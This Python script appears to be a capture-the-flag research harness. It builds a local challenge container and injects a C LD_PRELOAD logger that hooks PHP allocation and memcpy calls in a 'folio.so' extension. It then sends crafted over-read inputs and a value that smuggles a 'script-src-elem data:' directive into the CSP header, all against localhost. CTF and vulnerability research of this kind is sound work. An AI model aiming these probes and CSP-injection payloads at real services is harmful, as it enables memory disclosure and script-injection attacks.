#!/usr/bin/env python3
from __future__ import annotations

import collections
import http.client
import json
import os
import re
import shutil
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile
from pathlib import Path


ROOT = Path(__file__).resolve().parent
CHAL_ROOT = ROOT.parents[2]
WORK = ROOT / "work"
DIST = WORK / "handout_copy" / "dist"
IMAGE = "xdd-codex08"
CONTAINER = "xdd-codex08-preload"
BASE = "http://127.0.0.1:28080"
JSON_OUT = ROOT / "72_ldpreload_folio_alloc_logger.json"
TEXT_OUT = ROOT / "72_ldpreload_folio_alloc_logger.out"
PRELOAD_C = WORK / "72_preload.c"
PRELOAD_SO = WORK / "72_preload.so"
REMOTE_LOG = "/tmp/codex72_alloc.log"


C_SOURCE = r'''
#define _GNU_SOURCE
#include <dlfcn.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

static __thread int guard;
static int log_fd = -2;
static unsigned long seq_no;

static int get_log_fd(void) {
    if (log_fd != -2) return log_fd;
    const char *path = getenv("CODEX72_LOG");
    if (!path || !*path) path = "/tmp/codex72_alloc.log";
    log_fd = syscall(SYS_open, path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    return log_fd;
}

static const char *base_name(const char *s) {
    if (!s) return "?";
    const char *p = strrchr(s, '/');
    return p ? p + 1 : s;
}

static int should_log(const char *func, size_t a, void *caller, const char **file_out, const char **sym_out) {
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (caller) dladdr(caller, &info);
    const char *file = base_name(info.dli_fname);
    const char *sym = info.dli_sname ? info.dli_sname : "?";
    *file_out = file;
    *sym_out = sym;
    if (strstr(file, "folio.so")) return 1;
    if (!strcmp(func, "_emalloc") && a <= 10000) return 1;
    if (!strcmp(func, "_erealloc") && a <= 10000) return 1;
    if (!strcmp(func, "memcpy") && (a == 255 || (a >= 512 && a <= 10000))) return 1;
    return 0;
}

static void log_event(const char *func, size_t a, void *ret, void *p1, void *p2, void *caller) {
    if (guard) return;
    guard = 1;
    const char *file = "?";
    const char *sym = "?";
    if (!should_log(func, a, caller, &file, &sym)) {
        guard = 0;
        return;
    }
    char buf[512];
    unsigned long seq = __sync_add_and_fetch(&seq_no, 1);
    int n = snprintf(
        buf,
        sizeof(buf),
        "seq=%lu pid=%ld func=%s a=%zu ret=%p p1=%p p2=%p caller=%p file=%s sym=%s\n",
        seq,
        (long)getpid(),
        func,
        a,
        ret,
        p1,
        p2,
        caller,
        file,
        sym
    );
    int fd = get_log_fd();
    if (fd >= 0 && n > 0) syscall(SYS_write, fd, buf, (size_t)n);
    guard = 0;
}

void *_emalloc(size_t size) {
    static void *(*real_fn)(size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_emalloc");
    void *ret = real_fn ? real_fn(size) : NULL;
    log_event("_emalloc", size, ret, NULL, NULL, __builtin_return_address(0));
    return ret;
}

void *_erealloc(void *ptr, size_t size) {
    static void *(*real_fn)(void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "_erealloc");
    void *ret = real_fn ? real_fn(ptr, size) : NULL;
    log_event("_erealloc", size, ret, ptr, NULL, __builtin_return_address(0));
    return ret;
}

void *memcpy(void *dest, const void *src, size_t n) {
    static void *(*real_fn)(void *, const void *, size_t);
    if (!real_fn) real_fn = dlsym(RTLD_NEXT, "memcpy");
    void *ret = real_fn ? real_fn(dest, src, n) : dest;
    log_event("memcpy", n, ret, dest, (void *)src, __builtin_return_address(0));
    return ret;
}
'''


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None, timeout: int = 8) -> tuple[int, dict, bytes]:
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=timeout) as res:
            try:
                body = res.read(800_000)
            except http.client.IncompleteRead as exc:
                body = exc.partial or b""
            return res.status, dict(res.headers), body
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(800_000)
    except Exception as exc:
        return 0, {"X-Codex-Error": type(exc).__name__ + ":" + str(exc)}, b""


def run(cmd: list[str], cwd: Path | None = None, timeout: int = 60) -> subprocess.CompletedProcess[str]:
    return subprocess.run(cmd, cwd=str(cwd or CHAL_ROOT), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=timeout)


def ensure_dist_and_image() -> None:
    WORK.mkdir(exist_ok=True)
    if not DIST.exists():
        (WORK / "handout_copy").mkdir(exist_ok=True)
        with zipfile.ZipFile(CHAL_ROOT / "handout" / "dist.zip") as zf:
            zf.extractall(WORK / "handout_copy")
    p = run(["/Users/jeromequeck/CTF/sandbox/box", "--build", str(DIST), "-t", IMAGE], timeout=120)
    if p.returncode != 0:
        raise RuntimeError(f"image build failed\nstdout={p.stdout}\nstderr={p.stderr}")


def compile_preload() -> dict:
    WORK.mkdir(exist_ok=True)
    PRELOAD_C.write_text(C_SOURCE)
    p = run(
        [
            "/Users/jeromequeck/CTF/sandbox/box",
            str(ROOT),
            "bash",
            "-lc",
            "gcc -shared -fPIC -O2 -Wall -Wextra -o work/72_preload.so work/72_preload.c -ldl",
        ],
        cwd=CHAL_ROOT,
        timeout=60,
    )
    if p.returncode != 0 or not PRELOAD_SO.exists():
        raise RuntimeError(f"preload compile failed\nstdout={p.stdout}\nstderr={p.stderr}")
    return {"stdout": p.stdout, "stderr": p.stderr, "so_size": PRELOAD_SO.stat().st_size}


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def start_stack() -> dict:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run(["docker", "rm", "-f", "xdd-codex08-local"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p = run(
        [
            "docker",
            "run",
            "-d",
            "--name",
            CONTAINER,
            "--platform",
            "linux/amd64",
            "-v",
            f"{PRELOAD_SO}:/tmp/codex72_preload.so:ro",
            "-e",
            "LD_PRELOAD=/tmp/codex72_preload.so",
            "-e",
            f"CODEX72_LOG={REMOTE_LOG}",
            "-e",
            "PRIVATE_RECEIPT=NHNC{codex08_local_receipt_dom_clobber}",
            "-e",
            "STAMP_DIFFICULTY=1",
            "-p",
            "28080:8080",
            "-p",
            "28081:8081",
            IMAGE,
        ],
        timeout=40,
    )
    if p.returncode != 0:
        raise RuntimeError(f"docker run failed\nstdout={p.stdout}\nstderr={p.stderr}")
    for _ in range(80):
        status, _headers, _body = req("/")
        if status == 200:
            return {"container_id": p.stdout.strip()}
        time.sleep(0.25)
    logs = run(["docker", "logs", CONTAINER], timeout=20)
    raise RuntimeError(f"preload stack not ready\nstdout={p.stdout}\nstderr={p.stderr}\nlogs={logs.stdout}\nlogerr={logs.stderr}")


def stop_stack() -> None:
    subprocess.run(["docker", "rm", "-f", CONTAINER], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def create_note(name: bytes, memo: bytes = b"", slot: str = "codex72") -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or not re.search(r"id=[a-f0-9]{32}", loc):
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def clear_log() -> None:
    docker_exec(": > " + REMOTE_LOG + "; chmod 666 " + REMOTE_LOG, timeout=10)


def read_log() -> str:
    p = docker_exec("cat " + REMOTE_LOG + " 2>/dev/null || true", timeout=20)
    return p.stdout


def raw_carry_name() -> bytes:
    return b"''''" + (0x1800).to_bytes(2, "little")


def cases() -> list[tuple[str, bytes, bytes, str]]:
    directive = b"A; script-src-elem data:; x"
    return [
        ("normal_small", b"normal-name", b"memo", "NORMAL72"),
        ("known_raw_overread", raw_carry_name(), b"", "MARK72-RAW"),
        ("known_raw_overread_directive", raw_carry_name(), b"", "A; script-src-elem data:; x"),
        ("q04_len17ff_disconnect", b"''''" + (0x17FF).to_bytes(2, "little"), b"", "MARK72-17FF"),
        ("q06_len1800_disconnect", b"''''''" + (0x1800).to_bytes(2, "little"), b"", "MARK72-Q6"),
        ("q04_directive_tail", b"''''" + directive, b"", "MARK72-DTAIL"),
    ]


LINE_RE = re.compile(
    r"seq=(?P<seq>\d+) pid=(?P<pid>\d+) func=(?P<func>\S+) a=(?P<a>\d+) ret=(?P<ret>\S+) "
    r"p1=(?P<p1>\S+) p2=(?P<p2>\S+) caller=(?P<caller>\S+) file=(?P<file>\S+) sym=(?P<sym>\S+)"
)


def parse_log(raw: str) -> list[dict]:
    events = []
    for line in raw.splitlines():
        m = LINE_RE.search(line)
        if not m:
            continue
        d = m.groupdict()
        d["seq"] = int(d["seq"])
        d["a"] = int(d["a"])
        events.append(d)
    return events


def analyze_events(events: list[dict]) -> dict:
    folio_indices = [i for i, e in enumerate(events) if "folio.so" in e["file"]]
    folio_events = [events[i] for i in folio_indices]
    first = folio_indices[0] if folio_indices else None
    last = folio_indices[-1] if folio_indices else None
    window = []
    if first is not None:
        lo = max(0, first - 25)
        hi = min(len(events), (last or first) + 26)
        window = events[lo:hi]
    return {
        "event_count": len(events),
        "folio_event_count": len(folio_events),
        "folio_emallocs": [e for e in folio_events if e["func"] == "_emalloc"],
        "folio_memcpys": [e for e in folio_events if e["func"] == "memcpy"],
        "folio_sizes": dict(collections.Counter(str(e["a"]) for e in folio_events)),
        "all_emalloc_sizes_near_folio": dict(collections.Counter(str(e["a"]) for e in window if e["func"] == "_emalloc")),
        "window": window[:120],
    }


def main() -> int:
    ensure_dist_and_image()
    compile_info = compile_preload()
    start_info = start_stack()
    results = []
    try:
        for idx, (label, name, memo, carry) in enumerate(cases()):
            loc = create_note(name, memo, f"codex72-{idx}")
            clear_log()
            status, headers, body = req(loc + "&" + urllib.parse.urlencode({"carry": carry}), timeout=6)
            raw_log = read_log()
            log_path = WORK / f"72_alloc_{label}.log"
            log_path.write_text(raw_log)
            events = parse_log(raw_log)
            analysis = analyze_events(events)
            csp = headers.get("Content-Security-Policy", "")
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "memo_len": len(memo),
                    "carry_len": len(carry),
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "body_has_carry": carry.encode()[:12] in body,
                    "csp": csp,
                    "normal_nonce": bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp)),
                    "log_path": str(log_path.relative_to(ROOT)),
                    "analysis": analysis,
                }
            )
    finally:
        stop_stack()

    summary = {
        "base": BASE,
        "compile": compile_info,
        "start": start_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(summary, indent=2, sort_keys=True))

    lines = [
        "# LD_PRELOAD folio allocation logger",
        f"case_count={summary['case_count']} status_counts={summary['status_counts']} so_size={compile_info['so_size']}",
    ]
    for r in results:
        a = r["analysis"]
        folio_allocs = [(e["a"], e["ret"], e["caller"]) for e in a["folio_emallocs"]]
        folio_copies = [(e["a"], e["ret"], e["caller"]) for e in a["folio_memcpys"]]
        lines.append(
            f"{r['label']}: status={r['status']} err={r['error']} normal_nonce={r['normal_nonce']} "
            f"events={a['event_count']} folio_events={a['folio_event_count']} "
            f"folio_emallocs={folio_allocs} folio_memcpys={folio_copies} "
            f"near_sizes={a['all_emalloc_sizes_near_folio']} log={r['log_path']}"
        )
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
